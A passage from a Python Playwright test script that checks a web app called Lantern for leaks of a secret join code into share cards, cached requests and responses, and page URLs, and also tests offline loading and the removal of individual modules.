                o = open_card(BASE, OWN + "?share=" + addr_same); n = open_card(PAGE, OWN + "?share=" + addr_same)
                result("S-open-same", o[0]["ps"] == n[0]["ps"] and o[0]["same"] == n[0]["same"], [o[0]["ps"][:2], n[0]["ps"][:2]])
                result("S-open-reqs", o[1] == n[1] and o[2] == n[2], {"new": [x[:3] for x in n[1] if x not in o[1]][:3], "old": [x[:3] for x in o[1] if x not in n[1]][:3]})
                o = open_card(BASE, FAR); n = open_card(PAGE, FAR)
                result("S-dev-none", o[0]["ps"] == n[0]["ps"], [o[0]["ps"], n[0]["ps"]])
                o = open_card(BASE, OWN); n = open_card(PAGE, OWN)
                exp = list(o[0]["ps"])
                if W["sharingoff"] in exp: exp.insert(exp.index(W["sharingoff"]) + 1, W["each"])
                result("S-case3", n[0]["ps"] == exp, [exp, n[0]["ps"]])
            for cid, u in (("S-dev-sharelink", FAR + "?share=" + SHAREADDR + "#join=" + CODE), ("S-dev-qrlink", FAR + "#join=" + CODE)):
                reset(key=CODE)
                pg = open_page(u); pg.evaluate(CARD); time.sleep(1.5)
                cr = pg.evaluate(CARD_READ, None); lk = [x for x in pg.evaluate(LEAKS, CODE) if not x.startswith("performance")]
                ok = cr and not cr["canvases"] and CODE not in cr["text"] and "ABCD-2345" not in cr["text"] and not lk and not B.seen
                if cid == "S-dev-qrlink": ok = ok and W["joined"] in cr["ps"]
                result(cid, ok, [cr and cr["ps"], lk, len(B.seen)])
                shut(pg)
            reset(key=CODE)
            pg = open_page(FAR, kept=CODE); pg.evaluate(CARD); time.sleep(1.0)
            cr = pg.evaluate(CARD_READ, None)
            result("S-dev-held", W["joined"] in cr["ps"] and cr["button"], cr["ps"])
            try:
                pg.click("#share-test button:has-text('Type a new join code')"); time.sleep(0.4)
                result("S-dev-held-click", pg.evaluate(BAR)["shown"] and pg.evaluate("document.activeElement && document.activeElement.id") == "lantern-join-code", pg.evaluate(BAR)["ps"])
            except Exception as e:
                result("S-dev-held-click", False, str(e)[:150])
            shut(pg)
        part("S", _S)

        # ======================================================= W: the offline worker's cache
        case("W-keys", "worker installed with an open server, then keyed and opened with #join=: every Cache Storage key URL", "no code, no 'join='")
        case("W-reqhdrs", "...every stored request's headers", "no Authorization, no X-Api-Key, no code")
        case("W-resp", "...every stored response's headers and the first 2000 bytes of its body", "no code")
        case("W-offline", "...then the server stopped: / still opens from the cache", "opens")

        def _W():
            reset(key=None)
            ctx = br.new_context(viewport={"width": 1000, "height": 800}, service_workers="allow")
            pg = open_page(OWN, ctx=ctx)
            try: pg.wait_for_function("navigator.serviceWorker && navigator.serviceWorker.controller", timeout=20000)
            except Exception:
                pg.reload(wait_until="load")
                try: pg.wait_for_function("navigator.serviceWorker && navigator.serviceWorker.controller", timeout=20000)
                except Exception: pass
            ctrl = pg.evaluate("!!(navigator.serviceWorker && navigator.serviceWorker.controller)")
            shut_pg = pg
            A.cfg["key"] = CODE
            p2 = open_page(OWN + "?kit=1#join=" + CODE, ctx=ctx)
            time.sleep(1.0)
            p2.evaluate("""async () => { var u = ['index.html', './', 'manifest.webmanifest', 'icons/icon-192.png', 'places.txt', 'x/a?t=w', 'ai/wllama/index.js', 'v1/models', 'index.html#join=ABCD2345'];
              for (var i = 0; i < u.length; i++) { try { await fetch(u[i]); } catch (e) {} }
              try { await fetch('x/b', {headers: {'X-Api-Key': 'ABCD2345'}}); } catch (e) {} }""")
            time.sleep(1.5)
            dump = p2.evaluate("""async () => { var out = []; var names = await caches.keys();
              for (var n of names) { var c = await caches.open(n); var ks = await c.keys();
                for (var k of ks) { var h = []; k.headers.forEach(function (v, kk) { h.push(kk + ': ' + v); });
                  var r = await c.match(k), rh = []; if (r) r.headers.forEach(function (v, kk) { rh.push(kk + ': ' + v); });
                  var body = r ? (await r.clone().text()).slice(0, 2000) : '';
                  out.push({cache: n, url: k.url, headers: h, rh: rh, body: body.indexOf('ABCD2345') >= 0 ? 'HAS CODE' : 'clean'}); } } return out; }""")
            keys_bad = [d["url"] for d in dump if CODE in d["url"] or "join=" in d["url"]]
            hdr_bad = [(d["url"], d["headers"]) for d in dump if any(CODE in h or h.lower().startswith("authorization") or h.lower().startswith("x-api-key") for h in d["headers"])]
            resp_bad = [d["url"] for d in dump if d["body"] != "clean" or any(CODE in h for h in d["rh"])]
            result("W-keys", ctrl and dump and not keys_bad, [ctrl, len(dump), keys_bad])
            result("W-reqhdrs", ctrl and not hdr_bad, hdr_bad[:3])
            result("W-resp", ctrl and not resp_bad, resp_bad[:3])
            print("NOTE W: %d cache entries: %s" % (len(dump), [d["url"].replace(OWN, "/") for d in dump]), flush=True)
            # offline
            ctx.set_offline(True)
            p3 = ctx.new_page()
            try:
                p3.goto(OWN, wait_until="load", timeout=30000)
                ok = p3.evaluate("!!window.Lantern")
            except Exception as e:
                ok = False
            result("W-offline", ok, ok, safe=not ok)
            ctx.close()
        part("W", _W)

        # ======================================================= D: each module dropped
        def drop(src, name):
            s = src.decode("utf-8")
            a = s.find("// MODULE: %s - START" % name); b = s.find("// MODULE: %s - END" % name)
            if a < 0 or b < 0: return None
            b = s.find("\n", b) + 1
            return (s[:a] + s[b:]).encode("utf-8")
        DROPS = ["JOIN_CODE", "JOIN_PROMPT", "SHARE_CARD"]
        for m in DROPS:
            for sub in ("loads", "noerror", "behaves"):
                case("D-%s-%s" % (m, sub), "the page with %s cut out: %s" % (m, sub), "loads, no error, the others degrade plainly")

        def _D():
            for m in DROPS:
                pb = drop(PAGE, m)
                if pb is None:
                    for sub in ("loads", "noerror", "behaves"): result("D-%s-%s" % (m, sub), False, "module not found in the page")
                    continue
                reset(key=CODE, page=pb)
                pg = open_page(OWN + "?share=" + SHAREADDR + "#join=" + CODE)
                time.sleep(1.0)
                loaded = pg.evaluate("!!(window.Lantern && window.Lantern.ai)")
                pg.evaluate(CARD) if pg.evaluate("!!(window.Lantern.aiPanels || []).filter(function (x) { return x && x.id === 'share'; }).length") else None
                time.sleep(2.0)
                cr = pg.evaluate(CARD_READ, SHAREADDR + "#join=" + CODE)
                b = pg.evaluate(BAR)
                p2 = open_page(FAR, ctx=None)
                time.sleep(1.5)
                b2 = p2.evaluate(BAR)
                p2.evaluate(CARD) if p2.evaluate("!!(window.Lantern.aiPanels || []).filter(function (x) { return x && x.id === 'share'; }).length") else None
                time.sleep(0.5)
                errs = pg.errs + p2.errs
                result("D-%s-loads" % m, loaded, loaded)
                result("D-%s-noerror" % m, not errs, errs[:3])
                if m == "JOIN_CODE":
                    beh = cr is not None and cr["ps"] == [W["notconf"]] and not b["shown"] and not b2["shown"] and "join" not in pg.evaluate("location.href")
                    detail = [cr and cr["ps"], b["shown"], b2["shown"], pg.evaluate("location.href")]
                    # (the hash then stays in the address: the code is in location.href -- report it)
                elif m == "JOIN_PROMPT":
                    beh = cr is not None and cr["same"] is True and not b2["shown"] and p2.evaluate(JOIN)["state"] == "needed"
                    detail = [cr and cr["ps"][:2], b2]
                else:
                    beh = cr is None and b2["shown"] and pg.evaluate(JOIN)["state"] == "held"
                    detail = [cr, b2["shown"]]
                result("D-%s-behaves" % m, beh, detail, safe=(m == "JOIN_CODE" and not beh and cr is not None and cr["ps"] == [W["notconf"]]))
                shut(pg); shut(p2)
        part("D", _D)

        br.close()
    shutil.rmtree(tmp, ignore_errors=True)


if __name__ == "__main__":
    main()
    wrong = [r for r in RESULTS if r[1] == "WRONG"]
    safe = [r for r in RESULTS if r[1] == "safe-miss"]
    declared = set(c["id"] for c in CASES); ran = set(r[0] for r in RESULTS)
    missing = sorted(declared - ran)
    for m in missing: print("WRONG %s -- the case did not run" % m)
    out = os.environ.get("JOINPAGE2_OUT")
    if out:
        json.dump({"cases": CASES}, open(os.path.join(out, "inputs.json"), "w"), indent=1, ensure_ascii=False)
        json.dump([list(r) for r in RESULTS], open(os.path.join(out, "results.json"), "w"), indent=1, ensure_ascii=False, default=str)
    print("cases %d, ran %d, wrong %d, safe misses %d" % (len(CASES), len(RESULTS), len(wrong) + len(missing), len(safe)))
    if not wrong and not missing: print("ALL JOINPAGE2 REVIEW CHECKS PASS")
    sys.exit(1 if (wrong or missing) else 0)
